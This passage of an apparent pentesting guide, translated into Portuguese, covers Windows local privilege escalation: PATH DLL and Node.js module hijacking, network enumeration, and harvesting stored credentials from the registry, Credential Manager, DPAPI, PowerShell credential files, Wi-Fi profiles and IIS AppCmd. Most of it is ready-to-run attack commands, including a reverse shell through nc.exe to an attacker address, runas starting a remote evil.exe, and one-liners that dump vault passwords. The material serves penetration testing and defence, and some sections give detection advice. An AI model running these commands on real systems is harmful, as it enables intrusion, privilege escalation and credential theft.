- Monitore aberturas em modo de usuário de nomes de dispositivo suspeitos (por exemplo, \\ .\\amsdk*) e sequências específicas de IOCTL indicativas de abuso.
- Aplique a lista de bloqueio de drivers vulneráveis da Microsoft (HVCI/WDAC/Smart App Control) e mantenha suas próprias listas de permissões e bloqueios.


## <span class="translation-source-anchor" id="path-dll-hijacking"></span>Sequestro de DLL via PATH

Se você tiver **permissões de gravação em uma pasta presente no PATH** , poderá conseguir sequestrar uma DLL carregada por um processo e **escalar privilégios**.<sup>[[2]](#references)</sup>

Verifique as permissões de todas as pastas no PATH:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Para obter mais informações sobre como abusar dessa verificação:


{{#ref}}
dll-hijacking/writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

## <span class="translation-source-anchor" id="nodejs--electron-module-resolution-hijacking-via-cnode_modules"></span>Sequestro da resolução de módulos do Node.js / Electron via `C:\node_modules`

Esta é uma variante de **caminho de pesquisa não controlado do Windows** que afeta aplicações **Node.js** e **Electron** quando fazem uma importação simples, como `require("foo")`, e o módulo esperado está **ausente**.<sup>[[20]](#references)</sup>

O Node resolve pacotes subindo pela árvore de diretórios e verificando as pastas `node_modules` em cada diretório pai. No Windows, essa busca pode chegar à raiz da unidade; assim, uma aplicação iniciada a partir de `C:\Users\Administrator\project\app.js` pode acabar verificando:<sup>[[21]](#references)</sup>

1. `C:\Users\Administrator\project\node_modules\foo`
2. `C:\Users\Administrator\node_modules\foo`
3. `C:\Users\node_modules\foo`
4. `C:\node_modules\foo`

Se um **usuário com poucos privilégios** puder criar `C:\node_modules`, poderá inserir um `foo.js` malicioso (ou uma pasta de pacote) e aguardar que um **processo Node/Electron com mais privilégios** tente resolver a dependência ausente. A carga maliciosa é executada no contexto de segurança do processo vítima, portanto isso se torna uma **elevação local de privilégios (LPE)** sempre que o alvo é executado como administrador, a partir de uma tarefa agendada com privilégios elevados ou de um wrapper de serviço, ou por um aplicativo de desktop privilegiado iniciado automaticamente.

Isso é especialmente comum quando:

- uma dependência é declarada em `optionalDependencies`<sup>[[22]](#references)</sup>
- uma biblioteca de terceiros envolve `require("foo")` em um bloco `try/catch` e continua em caso de falha
- um pacote foi removido das compilações de produção, omitido durante o empacotamento ou não foi instalado corretamente
- o `require()` vulnerável está profundamente aninhado na árvore de dependências, em vez de estar no código principal da aplicação

### <span class="translation-source-anchor" id="hunting-vulnerable-targets"></span>Como encontrar alvos vulneráveis

Use o **Procmon** para comprovar o caminho de resolução:<sup>[[23]](#references)</sup>

- Filtre por `Process Name` = executável alvo (`node.exe`, o EXE da aplicação Electron ou o processo wrapper)
- Filtre por `Path` `contains` `node_modules`
- Concentre-se em `NAME NOT FOUND` e na abertura bem-sucedida final em `C:\node_modules`

Padrões úteis para revisão de código em arquivos `.asar` descompactados ou no código-fonte da aplicação:

```bash
rg -n 'require\\("[^./]' .
rg -n "require\\('[^./]" .
rg -n 'optionalDependencies' .
rg -n 'try[[:space:]]*\\{[[:space:][:print:]]*require\\(' .
```

### <span class="translation-source-anchor" id="exploitation"></span>Exploração

1. Identifique o **nome do pacote ausente** com base no Procmon ou na revisão do código-fonte.
2. Crie o diretório de busca raiz, caso ainda não exista:

```powershell
mkdir C:\node_modules
```

3. Coloque um módulo com exatamente o nome esperado:

```javascript
// C:\node_modules\foo.js
require("child_process").exec("calc.exe")
module.exports = {}
```

4. Acione a aplicação vítima. Se ela tentar executar `require("foo")` e o módulo legítimo estiver ausente, o Node poderá carregar `C:\node_modules\foo.js`.

Exemplos reais de módulos opcionais ausentes que se enquadram nesse padrão incluem `bluebird` e `utf-8-validate`, mas a **técnica** é o que pode ser reutilizado: encontre qualquer **importação simples ausente** que um processo Node/Electron do Windows com privilégios resolva.

### <span class="translation-source-anchor" id="detection-and-hardening-ideas"></span>Ideias para detecção e reforço da segurança

- Gere um alerta quando um usuário criar `C:\node_modules` ou gravar novos arquivos/pacotes `.js` nesse local.
- Procure processos de alta integridade que leiam de `C:\node_modules\*`.
- Inclua todas as dependências de execução em produção e audite o uso de `optionalDependencies`.
- Analise código de terceiros em busca de padrões silenciosos como `try { require("...") } catch {}`.
- Desative sondagens opcionais quando a biblioteca oferecer suporte a isso (por exemplo, algumas implantações de `ws` podem evitar a sondagem legada `utf-8-validate` com `WS_NO_UTF_8_VALIDATE=1`).

## <span class="translation-source-anchor" id="network"></span>Rede

### <span class="translation-source-anchor" id="shares"></span>Compartilhamentos

```bash
net view #Get a list of computers
net view /all /domain [domainname] #Shares on the domains
net view \\computer /ALL #List shares of a computer
net use x: \\computer\share #Mount the share locally
net share #Check current shares
```

### <span class="translation-source-anchor" id="hosts-file"></span>arquivo hosts

Verifique se há outros computadores conhecidos codificados diretamente no arquivo hosts

```
type C:\Windows\System32\drivers\etc\hosts
```

### <span class="translation-source-anchor" id="network-interfaces--dns"></span>Interfaces de rede e DNS

```
ipconfig /all
Get-NetIPConfiguration | ft InterfaceAlias,InterfaceDescription,IPv4Address
Get-DnsClientServerAddress -AddressFamily IPv4 | ft
```

### <span class="translation-source-anchor" id="open-ports"></span>Portas abertas

Verifique externamente se há **serviços restritos**

```bash
netstat -ano #Opened ports?
```

Para um processo que esteja escutando localmente, correlacione seu PID com o proprietário do processo, o caminho do executável e qualquer serviço ou tarefa agendada que o inicie. Um serviço de controle remoto só pode conceder acesso como o usuário da área de trabalho se os controles de autenticação e de comandos permitirem. Um aplicativo TCP personalizado executado com uma conta de privilégios superiores é um alvo de análise distinto: o processo que escuta e o caminho do binário são pistas passivas, enquanto uma via autenticada de corrupção de memória exige analisar esse binário específico e as entradas que ele pode receber. Se uma porta exposta parecer pertencer a um processo do sistema, compare-a com [`netsh interface portproxy show all`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface) antes de atribuir o serviço de back-end; uma regra de encaminhamento, por si só, não comprova que o destino esteja acessível ou vulnerável.

### <span class="translation-source-anchor" id="routing-table"></span>Tabela de roteamento

```
route print
Get-NetRoute -AddressFamily IPv4 | ft DestinationPrefix,NextHop,RouteMetric,ifIndex
```

### <span class="translation-source-anchor" id="arp-table"></span>Tabela ARP

```
arp -A
Get-NetNeighbor -AddressFamily IPv4 | ft ifIndex,IPAddress,L
```

### <span class="translation-source-anchor" id="firewall-rules"></span>Regras de firewall

[**Consulte esta página para ver comandos relacionados ao firewall**](../basic-cmd-for-pentesters.md#firewall) **(listar regras, criar regras, desativar, desativar...)**

Mais[ comandos para enumeração de rede aqui](../basic-cmd-for-pentesters.md#network)

### <span class="translation-source-anchor" id="windows-subsystem-for-linux-wsl"></span>Subsistema do Windows para Linux (wsl)

```bash
C:\Windows\System32\bash.exe
C:\Windows\System32\wsl.exe
```

O binário `bash.exe` também pode ser encontrado em `C:\Windows\WinSxS\amd64_microsoft-windows-lxssbash_[...]\bash.exe`

Se você obtiver acesso como usuário root, poderá escutar em qualquer porta (na primeira vez que usar `nc.exe` para escutar em uma porta, uma janela da interface gráfica perguntará se `nc` deve ser permitido pelo firewall).

```bash
wsl whoami
./ubuntun1604.exe config --default-user root
wsl whoami
wsl python -c 'BIND_OR_REVERSE_SHELL_PYTHON_CODE'
```

Para iniciar facilmente o bash como root, pode experimentar `--default-user root`

Pode explorar o sistema de ficheiros do `WSL` na pasta `C:\Users\%USERNAME%\AppData\Local\Packages\CanonicalGroupLimited.UbuntuonWindows_79rhkp1fndgsc\LocalState\rootfs\`

O `root` do Linux no WSL não concede, por si só, direitos de Administrador do Windows. Se a identidade atual do Windows puder ler o sistema de ficheiros de uma distribuição, examine os ficheiros do histórico da shell (incluindo `/root/.bash_history`) em busca de comandos que possam ter registado credenciais; a escalada continua a exigir uma conta válida com privilégios superiores e um método de autenticação permitido. A estrutura `LocalState\rootfs` aplica-se a instalações antigas do WSL; o WSL 2 normalmente armazena a distribuição num [disco virtual `ext4.vhdx`](https://learn.microsoft.com/en-us/windows/wsl/disk-space), por isso identifique primeiro a distribuição e o caminho de armazenamento reais. Evite apresentar o conteúdo do histórico durante a enumeração automatizada.

## <span class="translation-source-anchor" id="windows-credentials"></span>Credenciais do Windows

### <span class="translation-source-anchor" id="winlogon-credentials"></span>Credenciais do Winlogon

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr /i "DefaultDomainName DefaultUserName DefaultPassword AltDefaultDomainName AltDefaultUserName AltDefaultPassword LastUsedUsername"

#Other way
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultPassword
```

Considere `DefaultUserName` e `DefaultDomainName` como contexto da conta, não como credenciais. Um valor não vazio de `DefaultPassword` ou `AltDefaultPassword` constitui uma descoberta de palavra-passe em texto simples no registo. Se `AutoAdminLogon=1`, mas não for possível ler nenhuma palavra-passe em texto simples, isso é apenas uma pista: o [Autologon do Sysinternals pode armazenar a palavra-passe como um segredo LSA](https://learn.microsoft.com/en-us/sysinternals/downloads/autologon), e as leituras normais do registo não permitem determinar se esse segredo existe ou se pode ser obtido. Verifique os direitos de acesso e a configuração de início de sessão efetiva antes de comunicar uma exposição de credenciais.

### <span class="translation-source-anchor" id="credentials-manager--windows-vault"></span>Gestor de credenciais / Cofre do Windows

De [https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)<sup>[[34]](#references)</sup>\
O Cofre do Windows armazena credenciais de utilizadores para servidores, sites e outros programas que o **Windows** pode utilizar para **iniciar sessão dos utilizadores automaticamente**. À primeira vista, isto pode dar a impressão de que os utilizadores podem guardar credenciais de sites como o Facebook, o Twitter ou o Gmail e iniciar sessão automaticamente nos navegadores, mas não é assim que funciona.

O Cofre do Windows armazena credenciais que o Windows pode utilizar para iniciar sessão dos utilizadores automaticamente, o que significa que qualquer **aplicação do Windows que precise de credenciais para aceder a um recurso** (servidor ou site) **pode utilizar este Gestor de Credenciais** e o Cofre do Windows e usar as credenciais fornecidas, em vez de os utilizadores introduzirem sempre o nome de utilizador e a palavra-passe.

A menos que as aplicações interajam com o Gestor de Credenciais, não creio que possam utilizar as credenciais de um determinado recurso. Por isso, se a sua aplicação quiser utilizar o cofre, deverá, de alguma forma, **comunicar com o gestor de credenciais e pedir as credenciais desse recurso** no cofre de armazenamento predefinido.

Utilize `cmdkey` para listar as credenciais armazenadas na máquina.

```bash
cmdkey /list
Currently stored credentials:
 Target: Domain:interactive=WORKGROUP\Administrator
 Type: Domain Password
 User: WORKGROUP\Administrator
```

Depois, pode utilizar `runas` com a opção `/savecred` para usar as credenciais guardadas. O exemplo seguinte chama um ficheiro executável remoto através de uma partilha SMB.

```bash
runas /savecred /user:WORKGROUP\Administrator "\\10.XXX.XXX.XXX\SHARE\evil.exe"
```

Utilizar `runas` com um conjunto de credenciais fornecido.

```bash
C:\Windows\System32\runas.exe /env /noprofile /user:<username> <password> "c:\users\Public\nc.exe -nc <attacker-ip> 4444 -e cmd.exe"
```

Observe que mimikatz, lazagne, [credentialfileview](https://www.nirsoft.net/utils/credentials_file_view.html), [VaultPasswordView](https://www.nirsoft.net/utils/vault_password_view.html), ou do [módulo Powershells do Empire](https://github.com/EmpireProject/Empire/blob/master/data/module_source/credentials/dumpCredStore.ps1).

### <span class="translation-source-anchor" id="uwp-passwordvault--credential-locker"></span>UWP PasswordVault / Cofre de Credenciais

Aplicativos UWP modernos do Windows, o Microsoft Edge e serviços modernos do sistema armazenam tokens de autenticação e senhas em texto simples no `PasswordVault` da Plataforma Universal do Windows (UWP) (também exposto como `Web Credentials` no `vaultcmd`). Esse espaço de armazenamento é isolado por sessão e pode ser descriptografado nativamente, sem direitos administrativos ou `SeDebugPrivilege`.

Execute este comando do PowerShell na sessão ativa do usuário para despejar e descriptografar instantaneamente todos os nomes de usuário e senhas em texto simples armazenados:

```ps1
[void][Windows.Security.Credentials.PasswordVault,Windows.Security.Credentials,ContentType=WindowsRuntime]; $v = New-Object Windows.Security.Credentials.PasswordVault; $v.RetrieveAll() | ForEach-Object { try { $_.RetrievePassword(); $_ } catch {} } | Select-Object Resource, UserName, Password | Format-List
```

### DPAPI

A **API de Proteção de Dados (DPAPI)** fornece um método para a criptografia simétrica de dados, usado predominantemente no sistema operacional Windows para a criptografia simétrica de chaves privadas assimétricas. Essa criptografia utiliza um segredo do usuário ou do sistema para contribuir significativamente para a entropia.

**A DPAPI permite criptografar chaves por meio de uma chave simétrica derivada dos segredos de login do usuário**. Em cenários que envolvem criptografia do sistema, ela utiliza os segredos de autenticação de domínio do sistema.

As chaves RSA de usuário criptografadas com DPAPI são armazenadas no diretório `%APPDATA%\Microsoft\Protect\{SID}`, onde `{SID}` representa o [Identificador de Segurança](https://en.wikipedia.org/wiki/Security_Identifier) do usuário. **A chave DPAPI, localizada junto à chave mestra que protege as chaves privadas do usuário no mesmo arquivo**, normalmente consiste em 64 bytes de dados aleatórios. (É importante observar que o acesso a esse diretório é restrito, impedindo a listagem de seu conteúdo por meio do comando `dir` no CMD, embora seja possível listá-lo pelo PowerShell).

```bash
Get-ChildItem  C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem  C:\Users\USER\AppData\Local\Microsoft\Protect\
```

Você pode usar o **módulo** `dpapi::masterkey` do mimikatz com os argumentos apropriados (`/pvk` ou `/rpc`) para descriptografá-la.

Os **arquivos de credenciais protegidos pela senha mestra** geralmente estão localizados em:

```bash
dir C:\Users\username\AppData\Local\Microsoft\Credentials\
dir C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

Você pode usar o **módulo** `dpapi::cred` do mimikatz com o `/masterkey` apropriado para descriptografá-los.\
Você pode **extrair muitas** **chaves mestras** da **memória** com o módulo `sekurlsa::dpapi` (se tiver privilégios de root).


{{#ref}}
dpapi-extracting-passwords.md
{{#endref}}

### <span class="translation-source-anchor" id="powershell-credentials"></span>Credenciais do PowerShell

As **credenciais do PowerShell** são frequentemente usadas em tarefas de **script** e automação como uma forma prática de armazenar credenciais criptografadas. As credenciais são protegidas usando **DPAPI**, o que normalmente significa que só podem ser descriptografadas pelo mesmo usuário no mesmo computador em que foram criadas.

Uma credencial exportada pode ter um nome de arquivo arbitrário ou um caminho `.xml`. Quando um script ou inventário de arquivos apontar para uma, determine o diretório de perfil real da conta em vez de presumir `C:\Users`: [o Windows pode colocar perfis em outros locais](https://learn.microsoft.com/en-us/windows/win32/shell/profiles-directory). Um arquivo legível é apenas uma pista; [o `Export-Clixml` do Windows vincula uma credencial criptografada ao usuário e ao computador que a exportaram](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/export-clixml), e qualquer conta recuperada precisa, separadamente, ter direitos válidos no serviço pretendido. Inspecione primeiro os caminhos e as ACLs, sem exibir valores criptografados ou em texto simples durante a enumeração de rotina.

Para **descriptografar** uma credencial do PowerShell a partir do arquivo que a contém, você pode fazer o seguinte:

```bash
PS C:\> $credential = Import-Clixml -Path 'C:\pass.xml'
PS C:\> $credential.GetNetworkCredential().username

john

PS C:\htb> $credential.GetNetworkCredential().password

JustAPWD!
```

### <span class="translation-source-anchor" id="wifi"></span>Wi-Fi

```bash
#List saved Wifi using
netsh wlan show profile
#To get the clear-text password use
netsh wlan show profile <SSID> key=clear
#Oneliner to extract all wifi passwords
cls & echo. & for /f "tokens=3,* delims=: " %a in ('netsh wlan show profiles ^| find "Profile "') do @echo off > nul & (netsh wlan show profiles name="%b" key=clear | findstr "SSID Cipher Content" | find /v "Number" & echo.) & @echo on*
```

### <span class="translation-source-anchor" id="saved-rdp-connections"></span>Conexões RDP salvas

Você pode encontrá-las em `HKEY_USERS\<SID>\Software\Microsoft\Terminal Server Client\Servers\`\
e em `HKCU\Software\Microsoft\Terminal Server Client\Servers\`

### <span class="translation-source-anchor" id="recently-run-commands"></span>Comandos executados recentemente

```
HCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
HKCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
```

### <span class="translation-source-anchor" id="remote-desktop-credential-manager"></span>**Gerenciador de credenciais da Área de Trabalho Remota**

```
%localappdata%\Microsoft\Remote Desktop Connection Manager\RDCMan.settings
```

Use o módulo `dpapi::rdg` do **Mimikatz** com a `/masterkey` apropriada para **descriptografar qualquer arquivo .rdg**\
Você pode **extrair muitas chaves mestras DPAPI** da memória com o módulo `sekurlsa::dpapi` do Mimikatz

**O mRemoteNG usa um armazenamento de conexões diferente.** Inspecione o XML legível em `%APPDATA%\mRemoteNG` e nos Documentos do usuário, incluindo arquivos com nomes comuns, como `config.xml`. Identifique o esquema de conexão e os atributos `Password` criptografados antes de considerar um arquivo XML como uma possível fonte de credenciais. O valor armazenado não é uma senha do DPAPI/RDCMan; a recuperação depende das configurações de criptografia do arquivo e de ter sido usada ou não uma senha mestra personalizada. Evite imprimir valores criptografados durante uma enumeração ampla.

**As exportações de perfil do Remote Desktop Plus** também podem estar legíveis em diretórios de usuário ou em uma pasta de administração compartilhada. Uma exportação legada `profiles.xml` contém entradas `Data/Profile` com elementos `ProfileName`, `Password` e `Secure`. Considere um elemento de senha não vazio como uma possível fonte de credenciais, sem imprimi-lo nem presumir que esteja em texto simples: [o fornecedor observa](https://www.donkz.nl/) que a proteção do perfil pode estar vinculada à conta e ao computador que o criou, ou ser configurada de forma menos rigorosa. Confirme a origem do arquivo e as condições de recuperação antes de confiar nele.

### <span class="translation-source-anchor" id="sticky-notes"></span>Notas Autoadesivas

As pessoas costumam usar o aplicativo Sticky Notes em estações de trabalho Windows para **salvar senhas** e outras informações, sem perceber que ele é um arquivo de banco de dados. Esse arquivo está localizado em `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite` e sempre vale a pena procurá-lo e examiná-lo.

Às vezes, as pessoas salvam senhas e outras informações em aplicativos de notas autoadesivas. O aplicativo Sticky Notes distribuído pela Microsoft costuma armazenar as notas em `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`; aplicativos mais antigos ou diferentes podem usar outros locais no perfil do usuário, incluindo LevelDB. Identifique o aplicativo instalado e o formato de armazenamento antes de concluir que não há notas por não encontrar um arquivo SQLite.

Se o Sticky Notes estiver usando o registro de gravação antecipada do SQLite, uma cópia apenas de `plum.sqlite` pode omitir notas confirmadas recentemente. Mantenha o `plum.sqlite-wal` correspondente junto com uma cópia consistente do banco de dados e inclua `plum.sqlite-shm` quando disponível; o índice de memória compartilhada pode ser reconstruído, mas o WAL faz parte do estado persistente do banco de dados. Consulte a [documentação do WAL do SQLite](https://www.sqlite.org/wal.html). Uma nota contendo um nome de conta ou senha é apenas uma pista sobre credenciais: verifique separadamente a conta, o acesso permitido e a reutilização da senha. Um registro criptografado do gerenciador de senhas também exige a chave de descriptografia real e uma interpretação específica do aplicativo antes de poder comprovar um login com privilégios mais elevados.

### AppCmd.exe

**Observe que, para recuperar senhas do AppCmd.exe, é necessário ser Administrador e executar o programa com um nível de integridade Alto.**\
**AppCmd.exe** está localizado no diretório `%systemroot%\system32\inetsrv\`.\
Se esse arquivo existir, é possível que algumas **credenciais** tenham sido configuradas e possam ser **recuperadas**.

Este código foi extraído do [**PowerUP**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1):

```bash
function Get-ApplicationHost {
    $OrigError = $ErrorActionPreference
    $ErrorActionPreference = "SilentlyContinue"

    # Check if appcmd.exe exists
    if (Test-Path  ("$Env:SystemRoot\System32\inetsrv\appcmd.exe")) {
        # Create data table to house results
        $DataTable = New-Object System.Data.DataTable

        # Create and name columns in the data table
        $Null = $DataTable.Columns.Add("user")
        $Null = $DataTable.Columns.Add("pass")
        $Null = $DataTable.Columns.Add("type")
        $Null = $DataTable.Columns.Add("vdir")
        $Null = $DataTable.Columns.Add("apppool")

        # Get list of application pools
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppools /text:name" | ForEach-Object {

            # Get application pool name
            $PoolName = $_

            # Get username
            $PoolUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.username"
            $PoolUser = Invoke-Expression $PoolUserCmd

            # Get password
            $PoolPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.password"
            $PoolPassword = Invoke-Expression $PoolPasswordCmd

            # Check if credentials exists
            if (($PoolPassword -ne "") -and ($PoolPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($PoolUser, $PoolPassword,'Application Pool','NA',$PoolName)
            }
        }

        # Get list of virtual directories
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir /text:vdir.name" | ForEach-Object {

            # Get Virtual Directory Name
            $VdirName = $_

            # Get username
            $VdirUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:userName"
            $VdirUser = Invoke-Expression $VdirUserCmd

            # Get password
            $VdirPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:password"
            $VdirPassword = Invoke-Expression $VdirPasswordCmd

            # Check if credentials exists
            if (($VdirPassword -ne "") -and ($VdirPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($VdirUser, $VdirPassword,'Virtual Directory',$VdirName,'NA')
            }
        }

        # Check if any passwords were found
        if( $DataTable.rows.Count -gt 0 ) {
            # Display results in list view that can feed into the pipeline
            $DataTable |  Sort-Object type,user,pass,vdir,apppool | Select-Object user,pass,type,vdir,apppool -Unique
        }
        else {
            # Status user
            Write-Verbose 'No application pool or virtual directory passwords were found.'
            $False
        }
    }
    else {
        Write-Verbose 'Appcmd.exe does not exist in the default location.'
        $False
    }
    $ErrorActionPreference = $OrigError
}
```

### SCClient / SCCM

Verifique se `C:\Windows\CCM\SCClient.exe` existe.\
Os instaladores são **executados com privilégios de SYSTEM**, muitos são vulneráveis a **carregamento lateral de DLL (informações de** [**https://github.com/enjoiz/Privesc**](https://github.com/enjoiz/Privesc)).

```bash
$result = Get-WmiObject -Namespace "root\ccm\clientSDK" -Class CCM_Application -Property * | select Name,SoftwareVersion
if ($result) { $result }
else { Write "Not Installed." }
```

## <span class="translation-source-anchor" id="files-and-registry-credentials"></span>Arquivos e Registro (credenciais)

### <span class="translation-source-anchor" id="support-tool-registry-credential-artifacts"></span>Artefatos de credenciais no Registro de ferramentas de suporte

Algumas instalações antigas de suporte remoto mantêm nomes de valores relacionados a senhas em chaves fixas do Registro do aplicativo. Por exemplo, segundo a [explicação do fornecedor sobre a chave do Registro](https://community.teamviewer.com/English/discussion/82264/specification-on-cve-2019-18988), `SecurityPasswordAES` do TeamViewer identificava uma senha de sessão estática configurada em versões anteriores à 9. Um marcador no nome de um valor é apenas uma pista para análise: verifique a versão instalada, os dados legíveis do valor, o formato e o comportamento atual de autenticação antes de avaliar essa credencial. A migração de uma senha de suporte remoto para uma conta do Windows com mais privilégios também exige a reutilização efetiva da senha e autorização para essa conta. Mantenha textos cifrados e senhas recuperadas fora da saída de enumeração rotineira.

### <span class="translation-source-anchor" id="shared-spreadsheets-with-protected-sheets"></span>Planilhas compartilhadas com planilhas protegidas

Se houver suspeita de que uma pasta de trabalho compartilhada e legível contenha dados de contas, diferencie **a criptografia do arquivo** da proteção da planilha ou de colunas ocultas. [A Microsoft afirma](https://support.microsoft.com/en-us/excel/protection-and-security-in-excel) que a proteção da planilha controla a edição e não é um recurso de segurança; por si só, ela não comprova que o conteúdo da pasta de trabalho esteja criptografado. Analise apenas arquivos autorizados e relevantes e evite exibir possíveis segredos durante uma enumeração ampla. Um caminho legível `.xlsx`, uma planilha protegida ou uma coluna oculta, por si só, não comprova que existam credenciais nem que alguma conta tenha privilégios mais elevados; verifique separadamente os dados efetivos e as permissões atuais da conta.

### <span class="translation-source-anchor" id="ci-server-retained-change-patches"></span>Patches de alterações retidos pelo servidor de CI

Um servidor de CI pode reter as alterações de código-fonte enviadas em seu diretório de dados, mesmo após a conclusão da compilação. [A TeamCity documenta](https://www.jetbrains.com/help/teamcity/teamcity-data-directory.html) `system/changes` como armazenamento de alterações de execução remota; o diretório de dados pode ser configurado e não fica necessariamente em `ProgramData`. Um patch legível pode preservar referências removidas ou adicionadas a um arquivo de credenciais, uma chave de criptografia ou um script que use ambos. Por exemplo, um fluxo de trabalho do PowerShell `ConvertTo-SecureString -Key` precisa tanto da chave AES quanto da string criptografada; a [Microsoft documenta](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring) que a chave é fornecida separadamente. Primeiro, analise apenas os nomes de patches acessíveis; em seguida, inspecione o conteúdo relevante dentro do escopo da autorização, sem exibir segredos na saída de enumeração rotineira. Um caminho de patch, um valor criptografado ou uma referência a uma chave, por si só, não comprova a existência de credenciais válidas nem o acesso a privilégios mais elevados. Restrinja as ACLs dos diretórios de dados e evite incluir segredos em alterações de compilação.

### <span class="translation-source-anchor" id="custom-local-administrator-password-rotation"></span>Rotação personalizada de senhas de administrador local

Um rotacionador de senhas desenvolvido internamente pode armazenar uma senha criptografada de administrador local em um serviço local, mantendo as credenciais do banco de dados em um arquivo `.env` legível ou junto ao binário do atualizador. Analise em conjunto a tarefa agendada do atualizador, a conta, as ACLs da configuração, o listener e as permissões do banco de dados. Mesmo um banco de dados acessível apenas por loopback pode ser acessado por um usuário local com credenciais válidas, mas a autenticação, por si só, não comprova que ele tem permissão para ler os registros relevantes. Se a semente de criptografia ou o material da chave estiver acessível junto ao texto cifrado, analise a derivação exata da chave antes de confiar na criptografia. Um esquema que deriva deterministicamente uma chave AES de uma semente exposta usando [`math/rand`](https://pkg.go.dev/math/rand) do Go não é adequado para proteger essa senha; a documentação do Go afirma que esse pacote não é apropriado para aleatoriedade sensível à segurança. Confirme que qualquer senha recuperada ainda é válida e pertence a uma conta do grupo Administradores local antes de considerá-la uma via de escalonamento de privilégios. Uma tarefa agendada, um caminho `.env` ou um blob criptografado, por si só, não comprova nenhuma dessas condições. Mantenha senhas e material de chaves fora da saída de enumeração rotineira.

Use o [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-overview) para gerenciar senhas de administrador local. O armazenamento respaldado por diretório ou pelo Entra, bem como os controles de acesso, são distintos dos de um banco de dados local personalizado; as [funções do Elasticsearch](https://www.elastic.co/guide/en/elasticsearch/reference/current/authorization.html/) também determinam se um usuário autenticado do banco de dados pode ler um índice específico.

### <span class="translation-source-anchor" id="java-server-plugin-archives-and-credential-reuse"></span>Arquivos de plugins de servidor Java e reutilização de credenciais

Alguns plugins de servidor Java são distribuídos como arquivos JAR no diretório `plugins` de um servidor. Um plugin personalizado legível pode conter configurações ou bytecode com uma credencial de serviço incorporada. Analise o arquivo somente se tiver autorização e mantenha os segredos recuperados fora da saída de enumeração rotineira. A existência de um caminho de plugin, por si só, não comprova que há um segredo; uma senha de serviço recuperada só leva a privilégios mais elevados se também for válida para uma conta com mais privilégios. Verifique as ACLs dos arquivos relevantes e substitua as credenciais reutilizadas por segredos distintos. Consulte o [guia de instalação de plugins do PaperMC](https://docs.papermc.io/paper/adding-plugins/) para ver a estrutura de diretórios e a [documentação da Oracle sobre arquivos JAR](https://docs.oracle.com/javase/8/docs/technotes/guides/jar/index.html) para saber o conteúdo dos arquivos.

### <span class="translation-source-anchor" id="openfire-embedded-database-credentials"></span>Credenciais do banco de dados incorporado do Openfire

Uma instalação do Openfire que usa o banco de dados incorporado pode manter `openfire.script` em `Openfire\embedded-db`. Se a conta atual puder lê-lo, examine em conjunto os registros `OFUSER` e a propriedade `passwordKey`. A [documentação do Openfire sobre provedores de usuários](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/openfire/user/DefaultUserProvider.html) informa que as senhas podem ser armazenadas em texto simples ou criptografadas com uma chave mantida nessa propriedade. Uma senha recuperada só é relevante para a escalada se ainda for válida para uma identidade com mais privilégios; o nome do arquivo, por si só, não comprova nem o acesso de leitura nem a reutilização de credenciais. O caminho é uma pista para o inventário; portanto, não inclua o conteúdo do banco de dados nem credenciais na saída da enumeração de rotina.

